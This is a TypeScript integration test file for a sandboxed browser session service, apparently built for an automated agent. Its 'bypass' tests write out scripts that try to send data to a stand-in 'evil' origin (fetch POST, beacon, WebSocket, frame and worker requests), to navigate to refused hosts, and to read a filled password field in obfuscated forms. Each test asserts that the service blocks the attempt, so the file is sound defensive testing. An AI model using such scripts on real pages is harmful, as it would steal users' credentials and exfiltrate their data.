import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { createAgentBrowserDriver } from '../medium/browser/agent-browser-driver.js';
import { AB_BIN, closeBrowser, privateAgentBrowserEnv, probeServer, sleep, type ProbeServer } from '../medium/browser/real-chrome.testkit.js';
import { SessionService } from './service.js';
import { done, raw, refusal, script, sessionJob } from './session.testkit.js';

// Opt-in: the session service with a real agent-browser and Chrome, on pages served from 127.0.0.1, and the three ways round the rules that the safety rules name.
//   HOIKE_AB_BIN=/path/to/agent-browser pnpm vitest run src/session/service.integration.test.ts

const PASSWORD = 'correct-horse-9';

describe.skipIf(!AB_BIN)('a live session in a real browser', () => {
  const priv = privateAgentBrowserEnv();
  const made: Array<{ session: string; driver: ReturnType<typeof createAgentBrowserDriver> }> = [];
  let app: ProbeServer;
  let cdn: ProbeServer;
  let evil: ProbeServer;
  let service: SessionService;
  const local = (p: ProbeServer): string => p.origin.replace('127.0.0.1', 'localhost');

  beforeAll(async () => {
    cdn = await probeServer({});
    evil = await probeServer({ '/': '<h1>Elsewhere</h1>' });
    app = await probeServer({
      '/': `<!doctype html><title>Books</title><main><h1>Books</h1><a href="/book">Dune</a><label>Search <input id="q"></label><button onclick="fetch('/api/save',{method:'POST'}).catch(()=>0);document.querySelector('h1').textContent='Saved'">Save</button><img src="${cdn.origin}/logo.png" alt=""></main>`,
      '/book': '<!doctype html><title>Dune</title><main><h1>Dune</h1><p>A desert planet</p></main>',
      '/login': `<!doctype html><title>Sign in</title><main><h1>Sign in</h1><label>Email <input id="em"></label><label>Phrase <input id="pw" type="password"></label><a href="/">Home</a></main><script>document.getElementById('pw').value='${PASSWORD}';</script>`,
      '/shadow': `<!doctype html><title>Widget</title><main><h1>Widget</h1><iframe src="/login"></iframe></main>`,
    });
    service = new SessionService({
      keyType: 'customer', env: priv.env,
      createDriver: (session, o) => { const driver = createAgentBrowserDriver(session, { binary: AB_BIN!, env: o.env, initScript: o.initScript }); made.push({ session, driver }); return driver; },
    });
    expect((await service.hold(sessionJob(app.origin))).ok).toBe(true);
    await done(service, 'open');
  }, 90_000);
  afterAll(async () => {
    await service?.shutdown();
    for (const m of made) await closeBrowser(m.driver, { session: m.session, dir: priv.dir });
    await Promise.all([app, cdn, evil].map((p) => p?.close()));
    priv.cleanup();
  }, 60_000);

  it('open, execute, observe, inspect and emulate work on a page, and a write never reaches the app', async () => {
    const a = await done(service, 'execute', {
      steps: [{ event: { kind: 'fill', payload: 'sand' }, targetName: 'Search' }, { event: { kind: 'click' }, targetName: 'Dune' }], picture: 'always',
      story: { narrative: 'Find a book', doneWhen: [{ kind: 'text', contains: 'desert' }] },
    });
    expect(a.outcomes.map((o) => [o.status, o.reason])).toEqual([['pass', undefined], ['pass', undefined]]);
    expect(a.story?.done).toBe(true);
    expect(a.picture!.bytes).toBeGreaterThan(1000);
    expect(Object.keys(a.picture!.boxes ?? {}).length).toBeGreaterThan(0);

    await done(service, 'open');
    expect((await done(service, 'inspect', { verb: 'count', target: { selector: 'a' } })).value).toBe(1);
    await done(service, 'execute', { steps: [{ event: { kind: 'click' }, targetName: 'Save' }] });
    expect(app.hits.filter((h) => h.startsWith('POST'))).toEqual([]);
    const e = await done(service, 'emulate', { device: { width: 400, height: 700 }, settings: { colorScheme: 'dark' } });
    expect(e.screen?.viewport).toEqual({ width: 400, height: 700 });
    expect((await done(service, 'observe', { extras: ['storage', 'snapshot'] })).screen?.snapshot).toContain('Books');
    expect(cdn.hits).toContain('GET /logo.png'); // the app's own outside origin works
  }, 120_000);

  it('bypass 1: a script cannot fetch another origin, now, later, or from a frame or a worker', async () => {
    await done(service, 'open');
    const before = evil.hits.length;
    const a = await done(service, 'execute', script(`(async () => {
      const at = ['${evil.origin}/a', '${local(evil)}/b', 'http://www.books-live.test/c'];
      const tries = await Promise.all(at.map((u) => fetch(u, { mode: 'no-cors', method: 'POST', body: 'x' }).then((r) => r.type, () => 'failed')));
      setTimeout(() => fetch('${evil.origin}/later', { mode: 'no-cors' }), 800);
      const f = document.createElement('iframe'); f.srcdoc = "<script>fetch('${evil.origin}/frame',{mode:'no-cors'})</scr" + "ipt>"; document.body.append(f);
      new Worker(URL.createObjectURL(new Blob(["fetch('${evil.origin}/worker',{mode:'no-cors'})"])));
      new Image().src = '${evil.origin}/image'; navigator.sendBeacon('${evil.origin}/beacon', 'x'); try { new WebSocket('${evil.origin.replace('http', 'ws')}/ws'); } catch (e) {}
      const own = await fetch('/book').then((r) => r.status);
      return { tries: tries.length, own };
    })()`));
    expect(a.outcomes[0]!.result).toEqual({ tries: 3, own: 200 }); // the target still answers it
    await sleep(2_000);
    expect(evil.hits.slice(before)).toEqual([]);
    const seen = [...(a.refused ?? []), ...((await done(service, 'observe')).refused ?? [])].map((r) => r.address);
    expect(seen).toContain(evil.origin);
    expect(seen).toContain('http://www.books-live.test');
  }, 90_000);

  it('bypass 2: neither a script nor a raw command can take the browser to a refused host', async () => {
    const before = evil.hits.length;
    for (const url of [`${evil.origin}/`, 'http://www.books-live.test/']) {
      for (const body of [script(`location.href = '${url}'; 1`), script(`window.open('${url}'); 1`), raw('eval', `location.assign('${url}')`), raw('open', url), raw('tab', 'new', url)]) {
        await done(service, 'open');
        await done(service, 'execute', body);
        const now = await done(service, 'observe');
        expect(now.screen?.url.startsWith(app.origin)).toBe(true);
      }
    }
    expect(await refusal(service, 'open', { at: { url: 'http://www.books-live.test/' } })).toMatchObject({ code: 'env_not_staging' });
    expect(evil.hits.slice(before)).toEqual([]);
  }, 300_000);

  it('bypass 3: nothing reads a filled password field, in the page or in a frame of it', async () => {
    for (const path of ['/login', '/shadow']) {
      await done(service, 'open', { at: { url: path } });
      const pw = path === '/login' ? "document.getElementById('pw')" : "document.querySelector('iframe').contentDocument.getElementById('pw')";
      for (const body of [
        script(`${pw}.value`), script(`${pw}.value.split('').reverse().join('-')`), script(`throw new Error(btoa(${pw}.value))`),
        raw('eval', `${pw}.value`), raw('get', 'value', '#pw'), raw('get', 'html', 'body'), raw('wait', '--fn', `${pw}.value[0] === 'c'`),
      ]) {
        const a = await done(service, 'execute', body);
        expect(a.outcomes[0]).toMatchObject({ status: 'fail', reason: expect.stringContaining('sensitive_field') });
        const text = JSON.stringify(a);
        for (const form of [PASSWORD, [...PASSWORD].reverse().join('-'), Buffer.from(PASSWORD).toString('base64')]) expect(text).not.toContain(form);
      }
    }
    await done(service, 'open', { at: { url: '/login' } });
    expect(await refusal(service, 'inspect', { verb: 'value', target: { selector: '#pw' } })).toMatchObject({ code: 'sensitive_field' });
    expect(JSON.stringify(await done(service, 'observe', { detail: 'full', extras: ['snapshot', 'storage', 'console', 'network'] }))).not.toContain(PASSWORD);
    // The same script runs as soon as the field is gone.
    await done(service, 'open');
    expect((await done(service, 'execute', script('document.title'))).outcomes[0]).toMatchObject({ status: 'pass', result: 'Books' });
  }, 300_000);

  it('says the session is lost when its browser is killed', async () => {
    await done(service, 'open', { at: { url: '/book' } });
    const m = made.at(-1)!;
    await closeBrowser(undefined, { session: m.session, dir: priv.dir });
    expect(await refusal(service, 'observe')).toMatchObject({ code: 'session_lost' });
  }, 90_000);
});
